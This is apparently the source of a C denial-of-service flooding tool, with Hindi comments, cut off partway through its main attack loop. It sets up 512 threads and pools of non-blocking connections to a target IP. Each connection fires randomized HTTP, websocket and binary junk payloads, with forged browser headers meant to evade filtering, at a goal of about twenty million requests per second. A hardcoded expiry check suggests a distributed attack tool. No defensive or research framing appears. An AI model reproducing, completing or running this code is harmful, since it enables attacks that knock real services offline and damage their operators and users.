#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <signal.h>
#include <time.h>
#include <pthread.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>
#include <netdb.h>
#include <errno.h>
#include <sys/time.h>
#include <fcntl.h>
#include <stdatomic.h>
#include <poll.h>
#include <sys/resource.h>
#include <sched.h>
#include <math.h>

#define MAX_THREADS 512
#define TARGET_RPS 19999000
#define CONNECTION_POOL_SIZE 50
#define MAX_PAYLOAD_SIZE 4096

// एक्सपायरी डेट स्ट्रक्चर
typedef struct {
    int expiry_day;
    int expiry_month;
    int expiry_year;
    int is_expired;
} expiry_config_t;

typedef struct {
    char target_ip[INET_ADDRSTRLEN];
    int target_port;
    int duration;
    volatile atomic_int running;
    atomic_ulong total_requests;
    atomic_ulong total_bytes;
} attack_config_t;

typedef struct {
    attack_config_t *config;
    expiry_config_t *expiry;
    int thread_id;
    atomic_ulong requests_sent;
    atomic_ulong bytes_sent;
    pthread_t thread;
    int connection_pool[CONNECTION_POOL_SIZE];
    int pool_size;
    unsigned int seed;
} thread_data_t;

static attack_config_t config;
static expiry_config_t expiry_config;
static thread_data_t *threads;

// एक्सपायरी चेक फंक्शन
int check_expiry() {
    time_t now = time(NULL);
    struct tm *tm_now = localtime(&now);
    
    int current_year = tm_now->tm_year + 1900;
    int current_month = tm_now->tm_mon + 1;
    int current_day = tm_now->tm_mday;
    
    // हार्डकोडेड एक्सपायरी डेट - यहाँ आप डेट बदल सकते हैं
    int expiry_day = 11;    // 11 तारीख
    int expiry_month = 12;  // दिसंबर
    int expiry_year = 2025; // 2025
    
    // एक्सपायरी कॉन्फिग सेव करें
    expiry_config.expiry_day = expiry_day;
    expiry_config.expiry_month = expiry_month;
    expiry_config.expiry_year = expiry_year;
    
    // एक्सपायरी चेक
    if (current_year > expiry_year) {
        return 1;
    } else if (current_year == expiry_year) {
        if (current_month > expiry_month) {
            return 1;
        } else if (current_month == expiry_month) {
            if (current_day > expiry_day) {
                return 1;
            }
        }
    }
    
    return 0;
}

// एक्सपायरी डेट प्रिंट करने का फंक्शन
void print_expiry_info() {
    printf("[!] Program Expiry Date: %02d/%02d/%04d\n", 
           expiry_config.expiry_day, 
           expiry_config.expiry_month, 
           expiry_config.expiry_year);
    
    time_t now = time(NULL);
    struct tm *tm_now = localtime(&now);
    
    int current_year = tm_now->tm_year + 1900;
    int current_month = tm_now->tm_mon + 1;
    int current_day = tm_now->tm_mday;
    
    printf("[!] Current Date: %02d/%02d/%04d\n", 
           current_day, current_month, current_year);
    
    // दिनों की गणना
    struct tm expiry_tm = {0};
    expiry_tm.tm_year = expiry_config.expiry_year - 1900;
    expiry_tm.tm_mon = expiry_config.expiry_month - 1;
    expiry_tm.tm_mday = expiry_config.expiry_day;
    expiry_tm.tm_hour = 23;
    expiry_tm.tm_min = 59;
    expiry_tm.tm_sec = 59;
    
    time_t expiry_time = mktime(&expiry_tm);
    double days_left = difftime(expiry_time, now) / (60 * 60 * 24);
    
    if (days_left > 0) {
        printf("[+] Days remaining: %.0f\n", days_left);
    } else if (days_left < 0) {
        printf("[-] PROGRAM EXPIRED! %.0f days overdue\n", -days_left);
    } else {
        printf("[!] Last day today!\n");
    }
}

void secure_random_bytes(unsigned char *buffer, size_t length) {
    int fd = open("/dev/urandom", O_RDONLY);
    if (fd >= 0) {
        size_t total_read = 0;
        while (total_read < length) {
            ssize_t result = read(fd, buffer + total_read, length - total_read);
            if (result > 0) total_read += result;
        }
        close(fd);
    } else {
        for (size_t i = 0; i < length; i++) {
            buffer[i] = rand() % 256;
        }
    }
}

void generate_random_http_method(char *buffer) {
    const char *methods[] = {"GET", "POST", "PUT", "DELETE", "HEAD", "OPTIONS", "PATCH", "TRACE"};
    strcpy(buffer, methods[rand() % 8]);
}

void generate_random_url_path(char *buffer, size_t max_size, unsigned int seed) {
    const char *path_chars = "abcdefghijklmnopqrstuvwxyz0123456789-_";
    int path_depth = 2 + (rand_r(&seed) % 4);
    size_t pos = 0;
    
    for (int i = 0; i < path_depth && pos < max_size - 20; i++) {
        if (i > 0) buffer[pos++] = '/';
        
        int segment_len = 3 + (rand_r(&seed) % 10);
        for (int j = 0; j < segment_len && pos < max_size - 20; j++) {
            buffer[pos++] = path_chars[rand_r(&seed) % 38];
        }
    }
    
    int param_count = 1 + (rand_r(&seed) % 4);
    if (param_count > 0 && pos < max_size - 10) {
        buffer[pos++] = '?';
    }
    
    for (int i = 0; i < param_count && pos < max_size - 10; i++) {
        if (i > 0) buffer[pos++] = '&';
        
        int key_len = 3 + (rand_r(&seed) % 8);
        for (int j = 0; j < key_len && pos < max_size - 10; j++) {
            buffer[pos++] = path_chars[rand_r(&seed) % 38];
        }
        
        buffer[pos++] = '=';
        
        int val_len = 5 + (rand_r(&seed) % 15);
        for (int j = 0; j < val_len && pos < max_size - 5; j++) {
            buffer[pos++] = path_chars[rand_r(&seed) % 38];
        }
    }
    
    buffer[pos] = '\0';
}

void generate_random_user_agent(char *buffer, size_t max_size, unsigned int seed) {
    const char *browsers[] = {"Chrome", "Firefox", "Safari", "Edge", "Opera"};
    const char *oses[] = {"Windows NT 10.0", "Windows NT 6.1", "Macintosh; Intel Mac OS X 10_15", 
                         "X11; Linux x86_64", "X11; Ubuntu; Linux x86_64"};
    const char *engines[] = {"AppleWebKit/537.36", "Gecko/20100101", "AppleWebKit/605.1.15"};
    const char *rendering[] = {"KHTML, like Gecko", "Gecko/20100101 Firefox/119.0"};
    
    char version[20];
    snprintf(version, sizeof(version), "%d.%d", 80 + (rand_r(&seed) % 40), rand_r(&seed) % 10);
    
    snprintf(buffer, max_size, "Mozilla/5.0 (%s) %s (%s) %s Chrome/%s Safari/%s",
             oses[rand_r(&seed) % 5],
             engines[rand_r(&seed) % 3],
             rendering[rand_r(&seed) % 2],
             browsers[rand_r(&seed) % 5],
             version,
             version);
}

void generate_random_headers(char *buffer, size_t max_size, unsigned int seed) {
    size_t pos = 0;
    
    const char *header_names[] = {
        "Accept", "Accept-Language", "Accept-Encoding", "Cache-Control",
        "Connection", "Upgrade-Insecure-Requests", "DNT", "Sec-Fetch-Dest",
        "Sec-Fetch-Mode", "Sec-Fetch-Site", "Pragma", "TE"
    };
    
    const char *header_values[] = {
        "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "en-US,en;q=0.5", "gzip, deflate, br", "no-cache",
        "keep-alive", "1", "1", "document",
        "navigate", "none", "no-cache", "trailers"
    };
    
    int header_count = 5 + (rand_r(&seed) % 8);
    for (int i = 0; i < header_count && pos < max_size - 50; i++) {
        int header_idx = rand_r(&seed) % 12;
        int written = snprintf(buffer + pos, max_size - pos, "%s: %s\r\n", 
                             header_names[header_idx], header_values[header_idx]);
        if (written > 0) {
            pos += (size_t)written;
        }
    }
}

void generate_dynamic_json_payload(char *buffer, size_t max_size, unsigned int seed) {
    const char *json_keys[] = {"id", "timestamp", "data", "metadata", "payload", "request", "session", "user"};
    const char *data_types[] = {"analytics", "metrics", "logs", "events", "telemetry", "monitoring"};
    
    size_t pos = (size_t)snprintf(buffer, max_size, "{\n");
    
    int field_count = 5 + (rand_r(&seed) % 10);
    for (int i = 0; i < field_count && pos < max_size - 100; i++) {
        if (i > 0) {
            int written = snprintf(buffer + pos, max_size - pos, ",\n");
            if (written > 0) pos += (size_t)written;
        }
        
        const char *key = json_keys[rand_r(&seed) % 8];
        
        switch (rand_r(&seed) % 6) {
            case 0: {
                int written = snprintf(buffer + pos, max_size - pos, "  \"%s\": \"%s_%08x\"", 
                                    key, data_types[rand_r(&seed) % 6], rand_r(&seed));
                if (written > 0) pos += (size_t)written;
                break;
            }
            case 1: {
                int written = snprintf(buffer + pos, max_size - pos, "  \"%s\": %lu", 
                                    key, (unsigned long)(rand_r(&seed) * 1000UL));
                if (written > 0) pos += (size_t)written;
                break;
            }
            case 2: {
                int written = snprintf(buffer + pos, max_size - pos, "  \"%s\": %s", 
                                    key, (rand_r(&seed) % 2) ? "true" : "false");
                if (written > 0) pos += (size_t)written;
                break;
            }
            case 3: {
                int written = snprintf(buffer + pos, max_size - pos, "  \"%s\": {\"value\": %d, \"type\": \"%s\"}", 
                                    key, rand_r(&seed) % 1000, data_types[rand_r(&seed) % 6]);
                if (written > 0) pos += (size_t)written;
                break;
            }
            case 4: {
                int written = snprintf(buffer + pos, max_size - pos, "  \"%s\": [%d, %d, %d]", 
                                    key, rand_r(&seed) % 100, rand_r(&seed) % 100, rand_r(&seed) % 100);
                if (written > 0) pos += (size_t)written;
                break;
            }
            case 5: {
                int written = snprintf(buffer + pos, max_size - pos, "  \"%s\": \"", key);
                if (written > 0) pos += (size_t)written;
                
                int str_len = 20 + (rand_r(&seed) % 50);
                for (int j = 0; j < str_len && pos < max_size - 10; j++) {
                    buffer[pos++] = 'A' + (rand_r(&seed) % 26);
                }
                int end_written = snprintf(buffer + pos, max_size - pos, "\"");
                if (end_written > 0) pos += (size_t)end_written;
                break;
            }
        }
    }
    
    snprintf(buffer + pos, max_size - pos, "\n}");
}

size_t generate_advanced_payload(char *buffer, size_t max_size, int thread_id, unsigned long request_id, unsigned int seed) {
    int protocol_type = (request_id + thread_id) % 5;
    size_t payload_size = 0;
    
    switch (protocol_type) {
        case 0: {
            char method[16], path[256], user_agent[512];
            generate_random_http_method(method);
            generate_random_url_path(path, sizeof(path), seed);
            generate_random_user_agent(user_agent, sizeof(user_agent), seed);
            
            char headers[1024];
            generate_random_headers(headers, sizeof(headers), seed);
            
            int content_length = 100 + (rand_r(&seed) % 500);
            int written = snprintf(buffer, max_size,
                "%s %s HTTP/1.1\r\n"
                "Host: %s\r\n"
                "User-Agent: %s\r\n"
                "%s"
                "Content-Length: %u\r\n"
                "\r\n",
                method, path, config.target_ip, user_agent, headers,
                content_length);
            
            if (written > 0) payload_size = (size_t)written;
            
            char json_body[2048];
            generate_dynamic_json_payload(json_body, sizeof(json_body), seed);
            size_t json_len = strlen(json_body);
            if (payload_size + json_len < max_size) {
                strncpy(buffer + payload_size, json_body, max_size - payload_size - 1);
                payload_size += json_len;
            }
            break;
        }
        
        case 1: {
            struct __attribute__((packed)) {
                uint32_t magic;
                uint64_t timestamp;
                uint32_t sequence;
                uint16_t type;
                uint8_t flags;
                uint8_t reserved;
                uint32_t checksum;
            } header = {
                .magic = 0xDEADBEEF,
                .timestamp = (uint64_t)time(NULL) * 1000000ULL + request_id,
                .sequence = (uint32_t)request_id,
                .type = (uint16_t)(rand_r(&seed) % 256),
                .flags = (uint8_t)(rand_r(&seed) % 256),
                .reserved = 0,
                .checksum = (uint32_t)rand_r(&seed)
            };
            
            memcpy(buffer, &header, sizeof(header));
            payload_size = sizeof(header);
            
            int data_size = 100 + (rand_r(&seed) % 500);
            if (payload_size + (size_t)data_size < max_size) {
                secure_random_bytes((unsigned char*)buffer + payload_size, (size_t)data_size);
                payload_size += (size_t)data_size;
            }
            break;
        }
        
        case 2: {
            int written = snprintf(buffer, max_size,
                "GET /ws HTTP/1.1\r\n"
                "Host: %s\r\n"
                "Upgrade: websocket\r\n"
                "Connection: Upgrade\r\n"
                "Sec-WebSocket-Key: %08x%08x%08x%08x\r\n"
                "Sec-WebSocket-Version: 13\r\n"
                "\r\n",
                config.target_ip,
                rand_r(&seed), rand_r(&seed), rand_r(&seed), rand_r(&seed));
            
            if (written > 0) payload_size = (size_t)written;
            break;
        }
        
        case 3: {
            struct __attribute__((packed)) {
                char signature[4];
                uint32_t request_id;
                uint64_t nano_time;
                uint16_t thread_id;
                uint8_t payload_type;
                uint8_t compression;
                uint32_t data_crc;
            } custom_header = {
                .signature = {'S', 'O', 'U', 'L'},
                .request_id = (uint32_t)request_id,
                .nano_time = (uint64_t)request_id * 1000,
                .thread_id = (uint16_t)thread_id,
                .payload_type = (uint8_t)(rand_r(&seed) % 8),
                .compression = (uint8_t)(rand_r(&seed) % 4),
                .data_crc = (uint32_t)rand_r(&seed)
            };
            
            memcpy(buffer, &custom_header, sizeof(custom_header));
            payload_size = sizeof(custom_header);
            
            for (size_t i = payload_size; i < max_size - 1; i++) {
                buffer[i] = (char)((i * (size_t)thread_id + request_id) ^ (rand_r(&seed) % 256));
            }
            payload_size = max_size - 1;
            break;
        }
        
        case 4: {
            int segments = 3 + (rand_r(&seed) % 5);
            payload_size = 0;
            
            for (int i = 0; i < segments && payload_size < max_size - 100; i++) {
                int seg_type = rand_r(&seed) % 4;
                int seg_size = 50 + (rand_r(&seed) % 200);
                
                switch (seg_type) {
                    case 0: {
                        int written = snprintf(buffer + payload_size, max_size - payload_size,
                            "{\"seg%d\":{\"id\":%lu,\"rnd\":%u}}", i, request_id, rand_r(&seed));
                        if (written > 0) payload_size += (size_t)written;
                        break;
                    }
                    case 1: {
                        if (payload_size + (size_t)seg_size < max_size) {
                            secure_random_bytes((unsigned char*)buffer + payload_size, (size_t)seg_size);
                            payload_size += (size_t)seg_size;
                        }
                        break;
                    }
                    case 2: {
                        for (int j = 0; j < seg_size && payload_size < max_size - 1; j++) {
                            buffer[payload_size++] = 'A' + (rand_r(&seed) % 26);
                        }
                        break;
                    }
                    case 3: {
                        int written = snprintf(buffer + payload_size, max_size - payload_size,
                            "%lu:%u:%u:", request_id, rand_r(&seed), rand_r(&seed));
                        if (written > 0) payload_size += (size_t)written;
                        break;
                    }
                }
                
                if (i < segments - 1 && payload_size < max_size - 1) {
                    buffer[payload_size++] = '|';
                }
            }
            break;
        }
    }
    
    return payload_size;
}

int create_optimized_socket() {
    int sockfd = socket(AF_INET, SOCK_STREAM, 0);
    if (sockfd < 0) return -1;
    
    int optval = 1;
    setsockopt(sockfd, SOL_SOCKET, SO_REUSEADDR, &optval, sizeof(optval));
    setsockopt(sockfd, IPPROTO_TCP, TCP_NODELAY, &optval, sizeof(optval));
    setsockopt(sockfd, IPPROTO_TCP, TCP_QUICKACK, &optval, sizeof(optval));
    
    int buf_size = 1024 * 1024; 
    setsockopt(sockfd, SOL_SOCKET, SO_SNDBUF, &buf_size, sizeof(buf_size));
    
    fcntl(sockfd, F_SETFL, O_NONBLOCK);
    
    return sockfd;
}

int advanced_connect(int sockfd, struct sockaddr_in *addr) {
    int result = connect(sockfd, (struct sockaddr *)addr, sizeof(*addr));
    if (result == 0) return 0;
    
    if (errno == EINPROGRESS) {
        struct pollfd pfd = { .fd = sockfd, .events = POLLOUT };
        result = poll(&pfd, 1, 10);
        
        if (result > 0) {
            int error = 0;
            socklen_t len = sizeof(error);
            if (getsockopt(sockfd, SOL_SOCKET, SO_ERROR, &error, &len) == 0 && error == 0) {
                return 0;
            }
        }
    }
    
    return -1;
}

void *attack_thread(void *arg) {
    thread_data_t *tdata = (thread_data_t *)arg;
    attack_config_t *cfg = tdata->config;
    
    // एक्सपायरी चेक
    if (atomic_load(&expiry_config.is_expired)) {
        return NULL;
    }
    
    struct sockaddr_in dest_addr;
    memset(&dest_addr, 0, sizeof(dest_addr));
    dest_addr.sin_family = AF_INET;
    dest_addr.sin_port = htons(cfg->target_port);
    inet_pton(AF_INET, cfg->target_ip, &dest_addr.sin_addr);
    
    tdata->pool_size = 0;
    for (int i = 0; i < CONNECTION_POOL_SIZE; i++) {
        tdata->connection_pool[i] = create_optimized_socket();
        if (tdata->connection_pool[i] >= 0) {
            if (advanced_connect(tdata->connection_pool[i], &dest_addr) == 0) {
                tdata->pool_size++;
            } else {
                close(tdata->connection_pool[i]);
                tdata->connection_pool[i] = -1;
            }
        }
    }
    
    if (tdata->pool_size == 0) {
        printf("[-] Thread %d: No connections established\n", tdata->thread_id);
        return NULL;
    }
    
    char payload[MAX_PAYLOAD_SIZE];
    struct timeval tv_start, tv_now;
    gettimeofday(&tv_start, NULL);
    
    unsigned long long thread_start_time = (unsigned long long)tv_start.tv_sec * 1000000ULL + (unsigned long long)tv_start.tv_usec;
    
    double thread_rps = (double)TARGET_RPS / (double)MAX_THREADS;
    
    unsigned long requests_this_thread = 0;
    
    while (atomic_load(&cfg->running) && !atomic_load(&expiry_config.is_expired)) {
        // हर 1000 रिक्वेस्ट के बाद एक्सपायरी चेक
        if (requests_this_thread % 1000 == 0 && check_expiry()) {
            atomic_store(&expiry_config.is_expired, 1);
            atomic_store(&cfg->running, 0);
            break;
        }
        
        gettimeofday(&tv_now, NULL);
        unsigned long long current_time = (unsigned long long)tv_now.tv_sec * 1000000ULL + (unsigned long long)tv_now.tv_usec;
        unsigned long long elapsed = current_time - thread_start_time;
        
        if (elapsed >= (unsigned long long)cfg->duration * 1000000ULL) {
            break;
        }
        
        unsigned long target_requests = (unsigned long)((elapsed * thread_rps) / 1000000.0);
